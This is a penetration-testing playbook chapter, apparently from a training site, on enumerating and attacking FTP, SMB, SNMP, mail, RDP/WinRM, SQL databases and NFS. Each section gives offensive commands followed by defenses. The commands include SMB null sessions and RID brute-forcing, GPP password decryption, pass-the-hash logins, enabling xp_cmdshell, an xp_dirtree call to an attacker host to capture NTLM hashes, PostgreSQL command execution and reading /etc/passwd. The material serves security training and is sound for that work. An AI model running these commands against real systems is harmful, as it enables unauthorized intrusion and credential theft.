---
title: "Service & Protocol Attacks (FTP, SMB, DNS, Email, RDP & Databases)"
description: "Unified decision tree and practical enumeration playbook for core network services: FTP, SMB, NFS, SNMP, DNS, SMTP/IMAP/POP3, RDP, WinRM, and SQL databases."
chapter: 2
phase: "Service Attack Surface"
difficulty: "foundational"
order: 2
tags: ["enumeration", "smb", "ftp", "rdp", "smtp", "sql", "snmp", "netexec"]
relatedLinks:
  - label: "Active — HTB AD Walkthrough"
    href: "/labs/active/"
  - label: "DevHub — HTB Walkthrough"
    href: "/labs/devhub/"
---

## Operational Triage Decision Tree

Once Nmap finishes, avoid randomly running exploits. Triage open ports by **likelihood of credentials, misconfigurations, and code execution**:

```text
Open Port Found
 ├── 21 (FTP)          ──> Anonymous login? Uploadable web root? Readable configs?
 ├── 22 (SSH)          ──> Banner/version, user enum, key reuse, auth methods
 ├── 25/110/143 (Mail) ──> VRFY/EXPN, open relay, mailbox credential reuse
 ├── 53 (DNS)          ──> AXFR, internal SRV records, AD DC discovery
 ├── 80/443/8080 (Web) ──> Tech stack, vhosts, APIs, auth bypass, upload, RCE
 ├── 139/445 (SMB)     ──> Null session, signing, readable shares, GPP Groups.xml
 ├── 161 (SNMP/UDP)    ──> Community strings (`public`/`private`), process list leak
 ├── 1433/3306/5432    ──> Default/blank creds, xp_cmdshell, FILE read/write, UDF
 ├── 2049 (NFS)        ──> `showmount -e`, `no_root_squash`, readable home dirs
 ├── 3389 (RDP)        ──> NLA status, BlueKeep/CVE checks, valid credential access
 └── 5985/5986 (WinRM) ──> Credentialed PowerShell shell via `evil-winrm`
```

---

## 1. FTP (TCP 21)

FTP transmits credentials and data in cleartext unless wrapped in FTPS (`990`). Always test anonymous authentication first and check whether the FTP root overlaps with a web server directory.

```bash
# Nmap check for anonymous login and bounce
nmap -sV -p 21 --script ftp-anon,ftp-bounce,ftp-syst <TARGET_IP>

# Connect and list hidden files recursively
ftp <TARGET_IP> # user: anonymous / pass: anonymous
ftp> ls -la
ftp> binary
ftp> mget *
```

**High-value findings**: Web application source code, `web.config`, backup archives (`.zip`, `.bak`), SSH keys, or writable directories mapped to HTTP where uploading a webshell yields RCE.

**Defense**: Replace plain FTP with SFTP or FTPS, disable anonymous write/read access, and isolate FTP directories from web roots.

---

## 2. SMB & NetBIOS (TCP 139 / 445)

SMB is the single richest enumeration target on Windows and Samba networks. It exposes shares, user lists, password policies, named pipes, and Group Policy files (`SYSVOL`/`NETLOGON`).

### How SMB Fits Into Attacks

- **Null / Guest sessions**: Often allow share listing and RID cycling without credentials.
- **SMB Signing Disabled**: Enables **NTLM Relay** attacks (covered in Chapter 09). Always record signing status during initial triage.
- **Domain Shares**: `SYSVOL` and `NETLOGON` frequently contain legacy login scripts, `.vbs`/`.bat` files with hardcoded credentials, or historical Group Policy Preferences (`Groups.xml` containing AES-256 `cpassword` encrypted with a **publicly documented Microsoft key**).

```bash
# Modern unified enumeration with NetExec (nxc)
nxc smb <TARGET_IP>                                   # OS, domain, SMB signing status
nxc smb <TARGET_IP> -u '' -p '' --shares              # Null session share check
nxc smb <TARGET_IP> -u 'guest' -p '' --shares         # Guest session share check
nxc smb <TARGET_IP> -u 'user' -p 'pass' --shares      # Authenticated share perms
nxc smb <TARGET_IP> -u 'user' -p 'pass' --users       # Enumerate domain users
nxc smb <TARGET_IP> -u 'user' -p 'pass' --pass-pol    # Password & lockout policy
nxc smb <TARGET_IP> -u 'user' -p 'pass' --rid-brute   # RID cycling for usernames

# Connect interactively with smbclient
smbclient -L //<TARGET_IP> -N
smbclient //<TARGET_IP>/Replication -N -c 'recurse ON; prompt OFF; mget *'

# Decrypt legacy GPP cpassword if Groups.xml is recovered
gpp-decrypt "<CPASSWORD_BASE64>"
```

**Defense**: Disable SMBv1, **require SMB signing** across all domain hosts and servers, restrict anonymous/null access (`RestrictAnonymous`), and audit `SYSVOL` for legacy GPP XML credentials.

---

## 3. SNMP (UDP 161)

SNMP v1 and v2c authenticate with plaintext community strings (`public`, `private`, `manager`). Readable OID trees often leak running processes **including command-line arguments and passwords**, installed software, network interfaces, and user accounts.

```bash
# Brute-force community strings
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <TARGET_IP>

# Dump full MIB tree and filter interesting OIDs
snmpwalk -v2c -c public <TARGET_IP> 1.3.6.1.2.1.25.4.2.1.5  # Running process parameters
snmpwalk -v2c -c public <TARGET_IP> 1.3.6.1.4.1.77.1.2.25   # Windows user accounts
snmpwalk -v2c -c public <TARGET_IP> 1.3.6.1.2.1.6.13.1.3    # Listening TCP ports
```

**Defense**: Migrate to SNMPv3 with `authPriv` (SHA-256 + AES), restrict UDP 161 to management VLANs, and never pass secrets on process command lines.

---

## 4. Email Protocols (SMTP 25/465/587, POP3 110/995, IMAP 143/993)

Email services reveal valid employee accounts (for targeted password spraying), internal relay paths, and—when credentials are obtained—password resets, VPN onboarding guides, and internal attachments.

```bash
# Check SMTP commands, open relay, and user enumeration
nmap -p 25,465,587 --script smtp-commands,smtp-open-relay,smtp-enum-users <TARGET_IP>

# Enumerate users via VRFY / RCPT TO
smtp-user-enum -M VRFY -U users.txt -t <TARGET_IP>
smtp-user-enum -M RCPT -U users.txt -D corp.example -t <TARGET_IP>

# Authenticate to IMAP with recovered credentials
curl -k --url "imaps://<TARGET_IP>/INBOX" --user "user:pass" --request "EXAMINE INBOX"
```

**Defense**: Disable `VRFY`/`EXPN`, enforce authenticated submission with TLS, configure SPF/DKIM/DMARC, and alert on suspicious relay attempts.

---

## 5. RDP (TCP 3389) & WinRM (TCP 5985 / 5986)

RDP and WinRM are primary interactive access services on Windows.

```bash
# Check RDP security layer, NLA, and hostname
nmap -p 3389 --script rdp-ntlm-info,rdp-enum-encryption <TARGET_IP>

# Interactive RDP login (supports clipboard + drive forwarding)
xfreerdp3 /v:<TARGET_IP> /u:<USER> /p:'<PASS>' /d:<DOMAIN> +clipboard /dynamic-resolution

# Pass-the-Hash via RDP (requires Restricted Admin mode enabled)
xfreerdp3 /v:<TARGET_IP> /u:<USER> /pth:<NT_HASH> /d:<DOMAIN>

# Interactive WinRM shell (password or NTLM hash)
evil-winrm -i <TARGET_IP> -u '<USER>' -p '<PASS>'
evil-winrm -i <TARGET_IP> -u '<USER>' -H '<NT_HASH>'
```

**Historical & Modern RDP CVEs**: Verify patch levels against **BlueKeep** (`CVE-2019-0708`), **DejaBlue** (`CVE-2019-1181/1182`), and RDG/Gateway issues before considering exploitation—never fire memory-corruption exploits blindly on production hosts.

**Defense**: Require NLA (`Network Level Authentication`), place RDP behind a VPN/bastion with MFA, enforce `Remote Desktop Users` least privilege, and monitor Event ID `4624` (Logon Type `10` for RDP, Type `3` for WinRM).

---

## 6. SQL Databases (MSSQL 1433, MySQL 3306, PostgreSQL 5432)

Databases often bridge a low-privilege credential into operating system command execution or cross-domain NTLM hash capture.

### MSSQL (TCP 1433)

```bash
# Authenticate and enumerate linked servers / privileges
impacket-mssqlclient <DOMAIN>/<USER>:'<PASS>'@<TARGET_IP> -windows-auth

# Inside mssqlclient:
SQL> enum_impersonate
SQL> enum_links
SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami

# Capture service account Net-NTLMv2 hash via Responder (coerced SMB auth)
SQL> xp_dirtree '\\<ATTACKER_IP>\share'
```

### MySQL (TCP 3306) & PostgreSQL (TCP 5432)

```bash
# MySQL: check secure_file_priv and read files / write webshell
mysql -h <TARGET_IP> -u root -p -e "SHOW VARIABLES LIKE 'secure_file_priv';"
mysql -h <TARGET_IP> -u root -p -e "SELECT LOAD_FILE('/etc/passwd');"

# PostgreSQL: command execution as postgres user (superuser)
psql -h <TARGET_IP> -U postgres
postgres=# CREATE TABLE cmd_exec(cmd_output text);
postgres=# COPY cmd_exec FROM PROGRAM 'id';
postgres=# SELECT * FROM cmd_exec;
```

**Defense**: Run DB engines under unprivileged accounts, disable `xp_cmdshell`, set `secure_file_priv`, restrict network exposure to application subnets only, and audit outbound SMB/UNC connections from database servers.

---

## 7. NFS (TCP/UDP 2049)

```bash
# List exported shares and allowed subnets
showmount -e <TARGET_IP>

# Mount locally (if no_root_squash is enabled, a root-owned SUID binary on mount gives root)
sudo mkdir -p /mnt/nfs && sudo mount -t nfs -o nolock <TARGET_IP>:/export /mnt/nfs
```

**Defense**: Never use `no_root_squash` in `/etc/exports`; enforce `root_squash` and restrict exports to explicit IP allow-lists.

---

## Next Step

After discovering an exploitable surface and obtaining initial execution, move to **Chapter 03: Web Application Exploitation** (for HTTP/API surfaces) or **Chapter 04: Shells, Post-Exploitation Triage & Universal File Transfers**.
